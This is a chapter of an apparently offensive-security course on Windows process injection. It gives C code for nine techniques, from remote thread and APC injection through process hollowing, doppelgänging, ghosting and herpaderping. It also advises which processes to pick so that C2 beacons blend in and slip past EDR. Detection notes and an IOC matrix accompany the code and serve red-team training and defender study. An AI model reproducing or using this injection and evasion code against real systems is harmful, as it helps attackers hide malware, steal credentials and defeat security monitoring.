# 12 - Process Injection

Process injection is running your code inside another process. The goal: your shellcode/beacon operates under the identity and context of a legitimate process, making it harder to detect and attribute.

## Why Inject?

```
Without injection:
  malware.exe (PID 1234) → connects to C2, dumps creds, moves laterally
  EDR sees: unknown process doing bad things → flag, kill

With injection:
  explorer.exe (PID 5678) → connects to C2, dumps creds, moves laterally
  EDR sees: explorer.exe doing... network stuff? Accessing LSASS? Hmm.
```

Injection also lets you:
- Bypass per-process firewalling rules (inject into a process allowed to access the internet)
- Survive your initial payload being killed (beacon lives in another process)
- Access another process's memory space (read its secrets)
- Run in a process with higher integrity/privileges

## Technique 1: Classic Remote Thread Injection

The most basic and most detected technique. Four API calls:

```c
// Target: explorer.exe
HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, explorer_pid);

// 1. Allocate memory in the target
LPVOID remote_addr = VirtualAllocEx(hProc, NULL, shellcode_size,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

// 2. Write shellcode into target
WriteProcessMemory(hProc, remote_addr, shellcode, shellcode_size, NULL);

// 3. Change memory to executable
DWORD old;
VirtualProtectEx(hProc, remote_addr, shellcode_size, PAGE_EXECUTE_READ, &old);

// 4. Create a thread in the target that runs the shellcode
HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                                     (LPTHREAD_START_ROUTINE)remote_addr,
                                     NULL, 0, NULL);
WaitForSingleObject(hThread, INFINITE);
```

**Detection surface:**
- `OpenProcess` with `PROCESS_ALL_ACCESS` on another process → object callback, ETW
- `VirtualAllocEx` in another process → hooked, logged
- `WriteProcessMemory` → hooked, logged
- `VirtualProtectEx` to executable → hooked, logged
- `CreateRemoteThread` → kernel callback fires, Sysmon Event 8

Every single call is monitored. This is a training exercise, not an OPSEC technique.

## Technique 2: APC Injection

Instead of creating a new thread (which is very suspicious), queue your shellcode as an **Asynchronous Procedure Call (APC)** on an existing thread.

An APC executes when the target thread enters an **alertable wait state** (calls `SleepEx`, `WaitForSingleObjectEx`, `SignalObjectAndWait`, etc.).

```c
// 1. Find a thread in the target process
HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);

// 2. Allocate + write shellcode (same as before)
LPVOID addr = VirtualAllocEx(hProc, NULL, sc_size, MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(hProc, addr, shellcode, sc_size, NULL);
VirtualProtectEx(hProc, addr, sc_size, PAGE_EXECUTE_READ, &old);

// 3. Queue APC on a thread in the target
// Must find an alertable thread - enumerate with Thread32First/Next
HANDLE hThread = OpenThread(THREAD_SET_CONTEXT, FALSE, target_tid);
QueueUserAPC((PAPCFUNC)addr, hThread, 0);
```

**Problem:** The target thread must enter an alertable wait. If it never does, your APC never runs. You may need to queue APCs on multiple threads and hope one enters an alertable state.

**Detection:** Still requires `OpenProcess`, `VirtualAllocEx`, `WriteProcessMemory`. `QueueUserAPC` is hooked. But no `CreateRemoteThread` - slightly stealthier.

## Technique 3: Early Bird Injection

Combines APC injection with process creation. Create a process **suspended**, queue your APC before EDR hooks are installed, then resume:

```c
STARTUPINFO si = { sizeof(si) };
PROCESS_INFORMATION pi;

// 1. Create target process SUSPENDED
CreateProcess(NULL, "C:\\Windows\\System32\\svchost.exe",
              NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);

// 2. Allocate + write shellcode into the new process
LPVOID addr = VirtualAllocEx(pi.hProcess, NULL, sc_size, MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(pi.hProcess, addr, shellcode, sc_size, NULL);
VirtualProtectEx(pi.hProcess, addr, sc_size, PAGE_EXECUTE_READ, &old);

// 3. Queue APC on the main thread (which hasn't started yet)
QueueUserAPC((PAPCFUNC)addr, pi.hThread, 0);

// 4. Resume - APC runs before the process's normal entry point
//    AND potentially before EDR's hooks are installed
ResumeThread(pi.hThread);
```

**Why it works:** The APC is queued before the process starts executing. When the main thread resumes, it processes queued APCs before running the entry point. If the EDR's hook DLL isn't loaded yet, the shellcode runs un-hooked.

**Detection:** Modern EDRs hook from the kernel driver before any user-mode APC can run, closing this window. But the process creation in suspended state is itself an IOC.

## Technique 4: Thread Hijacking

Don't create any new thread or APC - hijack an existing thread by modifying its instruction pointer:

```c
// 1. Open process and find a thread
HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);
HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, target_tid);

// 2. Allocate + write shellcode
LPVOID addr = VirtualAllocEx(hProc, NULL, sc_size, MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(hProc, addr, shellcode, sc_size, NULL);
VirtualProtectEx(hProc, addr, sc_size, PAGE_EXECUTE_READ, &old);

// 3. Suspend the target thread
SuspendThread(hThread);

// 4. Get its context (registers)
CONTEXT ctx;
ctx.ContextFlags = CONTEXT_FULL;
GetThreadContext(hThread, &ctx);

// 5. Save original RIP (so shellcode can return to normal execution)
DWORD64 original_rip = ctx.Rip;

// 6. Point RIP to shellcode
ctx.Rip = (DWORD64)addr;

// 7. Set the modified context
SetThreadContext(hThread, &ctx);

// 8. Resume - thread now executes shellcode
ResumeThread(hThread);
```

**Advantage:** No thread creation, no APC - fewer IOCs. Just suspend/resume + context modification.

**Disadvantage:** If the shellcode doesn't restore the original thread context and return properly, the target process crashes. The shellcode must save registers, run its payload, restore registers, and jump back to `original_rip`.

**Detection:** `SuspendThread` + `GetThreadContext` + `SetThreadContext` on another process is monitored. `NtSetContextThread` is hooked.

## Technique 5: NtMapViewOfSection (Section Injection)

Avoid `WriteProcessMemory` entirely by using shared memory sections:

```c
// 1. Create a section (shared memory) with RWX permissions
HANDLE hSection;
LARGE_INTEGER maxSize = { sc_size };
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &maxSize,
                PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);

// 2. Map the section into YOUR process (writable)
PVOID local_addr = NULL;
SIZE_T viewSize = 0;
NtMapViewOfSection(hSection, GetCurrentProcess(), &local_addr, 0, sc_size,
                   NULL, &viewSize, ViewUnmap, 0, PAGE_READWRITE);

// 3. Map the SAME section into the TARGET process (executable)
PVOID remote_addr = NULL;
viewSize = 0;
NtMapViewOfSection(hSection, hTarget, &remote_addr, 0, sc_size,
                   NULL, &viewSize, ViewUnmap, 0, PAGE_EXECUTE_READ);

// 4. Write shellcode to YOUR local mapping
memcpy(local_addr, shellcode, sc_size);
// The bytes appear in the target process too - it's shared memory

// 5. Execute via APC or remote thread
QueueUserAPC((PAPCFUNC)remote_addr, hTargetThread, 0);

// 6. Unmap from your process
NtUnmapViewOfSection(GetCurrentProcess(), local_addr);
```

**Key difference:** No `WriteProcessMemory` call - the write happens through shared memory. One fewer hooked API crossed.

## Technique 6: Process Hollowing

Replace an entire legitimate process with your payload:

```c
STARTUPINFO si = { sizeof(si) };
PROCESS_INFORMATION pi;

// 1. Create target process SUSPENDED
CreateProcess(NULL, "C:\\Windows\\System32\\svchost.exe",
              NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);

// 2. Get the PEB to find the image base
CONTEXT ctx;
ctx.ContextFlags = CONTEXT_FULL;
GetThreadContext(pi.hThread, &ctx);

// Read PEB->ImageBaseAddress
PVOID imageBase;
ReadProcessMemory(pi.hProcess, (PVOID)(ctx.Rdx + 0x10), &imageBase, sizeof(PVOID), NULL);
// ctx.Rdx = PEB address on x64

// 3. Unmap the original image
NtUnmapViewOfSection(pi.hProcess, imageBase);

// 4. Allocate memory at the same base address
PVOID newBase = VirtualAllocEx(pi.hProcess, imageBase, payload_size,
                                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

// 5. Write your PE (headers + sections)
WriteProcessMemory(pi.hProcess, newBase, payload_pe, payload_headers_size, NULL);
for (int i = 0; i < num_sections; i++) {
    WriteProcessMemory(pi.hProcess,
                       (BYTE*)newBase + sections[i].VirtualAddress,
                       payload_data + sections[i].PointerToRawData,
                       sections[i].SizeOfRawData, NULL);
}

// 6. Update PEB->ImageBaseAddress to point to our image
WriteProcessMemory(pi.hProcess, (PVOID)(ctx.Rdx + 0x10), &newBase, sizeof(PVOID), NULL);

// 7. Set entry point
ctx.Rcx = (DWORD64)newBase + payload_entry_point_rva;
SetThreadContext(pi.hThread, &ctx);

// 8. Resume
ResumeThread(pi.hThread);
```

**Result:** Task Manager shows "svchost.exe" but it's running your code.

**Detection:**
- Process created suspended then modified → strong IOC
- Memory image doesn't match the file on disk (EDR/forensics compare)
- `NtUnmapViewOfSection` on the main image is very unusual
- Sysmon detects hollowed processes

## Technique 7: Process Doppelgänging

Uses **NTFS Transactions (TxF)** to create a process from a file that never actually exists on disk:

```c
// 1. Create an NTFS transaction
HANDLE hTransaction;
NtCreateTransaction(&hTransaction, TRANSACTION_ALL_ACCESS, NULL, NULL, NULL, 0, 0, NULL, NULL, NULL);

// 2. Create a transacted file (exists only within the transaction)
HANDLE hTransactedFile = CreateFileTransacted("C:\\Windows\\Temp\\legit.exe",
    GENERIC_WRITE | GENERIC_READ, 0, NULL, CREATE_ALWAYS,
    FILE_ATTRIBUTE_NORMAL, NULL, hTransaction, NULL, NULL);

// 3. Write your malicious PE to the transacted file
WriteFile(hTransactedFile, malicious_pe, pe_size, &written, NULL);

// 4. Create a section from the transacted file
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY,
                SEC_IMAGE, hTransactedFile);

// 5. ROLLBACK the transaction - the file disappears from disk
NtRollbackTransaction(hTransaction, TRUE);
// The section still exists in memory even though the file is gone

// 6. Create a process from the section
HANDLE hProcess, hThread;
NtCreateProcessEx(&hProcess, PROCESS_ALL_ACCESS, NULL, GetCurrentProcess(),
                   0, hSection, NULL, NULL, FALSE);

// 7. Set up process parameters (command line, environment, etc.)
// ... (complex - involves RtlCreateProcessParametersEx, writing to PEB)

// 8. Create initial thread
NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProcess,
                  entry_point, NULL, FALSE, 0, 0, 0, NULL);
```

**Why it's powerful:** The malicious PE was written to a transacted file that was rolled back. The file never persisted on disk. But the section (memory mapping) created from it survives the rollback. EDR's minifilter may not scan a file that doesn't persist.

**Limitations:** TxF is deprecated starting Windows 10. Some AV/EDR specifically monitors TxF operations now.

## Technique 8: Process Ghosting

Similar concept to doppelgänging, but uses file deletion timing instead of transactions:

```c
// 1. Create a temporary file
HANDLE hFile = CreateFile("C:\\Temp\\ghost.exe", GENERIC_WRITE | DELETE,
                           0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);

// 2. Mark it for deletion (FILE_DISPOSITION_INFORMATION)
FILE_DISPOSITION_INFO info = { TRUE };
SetFileInformationByHandle(hFile, FileDispositionInfo, &info, sizeof(info));
// File is now "delete-pending" - will be deleted when handle closes
// But it's still open and accessible through our handle

// 3. Write the malicious PE
WriteFile(hFile, malicious_pe, pe_size, &written, NULL);

// 4. Create a section from the delete-pending file
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL,
                PAGE_READONLY, SEC_IMAGE, hFile);

// 5. Close the file handle - file is deleted from disk
CloseHandle(hFile);
// The section survives - the process image is in memory

// 6. Create process from section (same as doppelgänging)
NtCreateProcessEx(&hProcess, ...);
```

**Key insight:** A file marked for deletion is in a special state - it exists (open handle), but AV might not be able to scan it because new opens are blocked. The section persists after the file is deleted.

## Technique 9: Process Herpaderping

Modify the file on disk **after** the section is created but **before** the kernel finishes scanning:

```c
// 1. Create a file and write malicious PE
HANDLE hFile = CreateFile("C:\\Temp\\legit.exe", GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ, NULL, CREATE_ALWAYS, 0, NULL);
WriteFile(hFile, malicious_pe, pe_size, &written, NULL);

// 2. Create a section from the malicious file
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL,
                PAGE_READONLY, SEC_IMAGE, hFile);
// The section has the MALICIOUS content locked in

// 3. NOW overwrite the file with a LEGITIMATE PE
SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
WriteFile(hFile, legitimate_pe, legit_size, &written, NULL);
// The file on disk now looks clean

// 4. Create the process from the section
NtCreateProcessEx(&hProcess, ...);

// 5. When EDR checks the file on disk - it sees the legitimate PE
//    But the process is actually running the malicious PE from the section
```

**Why it works:** `NtCreateSection` reads the file content into the section at creation time. Subsequent changes to the file don't affect the section. EDR may scan the file after the section is created, seeing the clean version, while the process runs the malicious one.

## Choosing an Injection Target

Not all processes are equal targets:

```
Good targets (blend in):
  explorer.exe    - always running, does lots of things, good cover
  svchost.exe     - many instances, hard to distinguish suspicious activity
  RuntimeBroker.exe - common background process
  dllhost.exe     - COM surrogate, runs frequently
  taskhostw.exe   - task scheduler host

Bad targets (stand out):
  notepad.exe     - simple app, shouldn't make network connections
  calc.exe        - same issue
  lsass.exe       - protected, object callbacks block access
  csrss.exe       - PPL protected
  services.exe    - critical, monitored closely
```

**Process selection criteria:**
- Already running (don't create new processes)
- Makes network connections normally (for C2 callbacks)
- Runs at the right integrity level
- Has the right access to resources you need
- Not protected (PPL/PPL-AntiMalware)

## Detection Matrix

| Technique | APIs Used | Key IOC | Stealth |
|-----------|----------|---------|---------|
| Remote Thread | OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread | Remote thread creation (Sysmon 8) | Low |
| APC Injection | OpenProcess, VirtualAllocEx, WriteProcessMemory, QueueUserAPC | APC to foreign process | Medium |
| Early Bird | CreateProcess(SUSPENDED), VirtualAllocEx, WriteProcessMemory, QueueUserAPC | Suspended process + APC | Medium |
| Thread Hijacking | OpenThread, SuspendThread, SetThreadContext, ResumeThread | Context modification | Medium-High |
| Section Injection | NtCreateSection, NtMapViewOfSection | No WriteProcessMemory | High |
| Process Hollowing | CreateProcess(SUSPENDED), NtUnmapViewOfSection, WriteProcessMemory | Image unmapped + rewritten | Medium |
| Doppelgänging | TxF + NtCreateSection + NtCreateProcessEx | Transacted file operations | High |
| Ghosting | Delete-pending file + NtCreateSection | File gone before scan | High |
| Herpaderping | NtCreateSection + overwrite file | File/section mismatch | High |

---

## Key Takeaways

1. Classic remote thread injection uses four monitored APIs - it's a baseline to understand, not a production technique
2. APC injection avoids thread creation but requires an alertable target thread
3. Early Bird exploits the race between process creation and EDR hook installation
4. Thread hijacking is stealthier (no new thread/APC) but risks crashing the target
5. Section injection via `NtMapViewOfSection` eliminates `WriteProcessMemory` from the call sequence
6. Process hollowing replaces an entire process image - detected by memory/disk comparison
7. Doppelgänging, ghosting, and herpaderping abuse file system timing to evade on-disk scanning
8. Target process selection matters as much as the injection technique itself

---

[← Previous: 11 - Shellcode & Loaders](11-shellcode-and-loaders.md) | [Next: 13 - Module Stomping →](13-module-stomping.md)
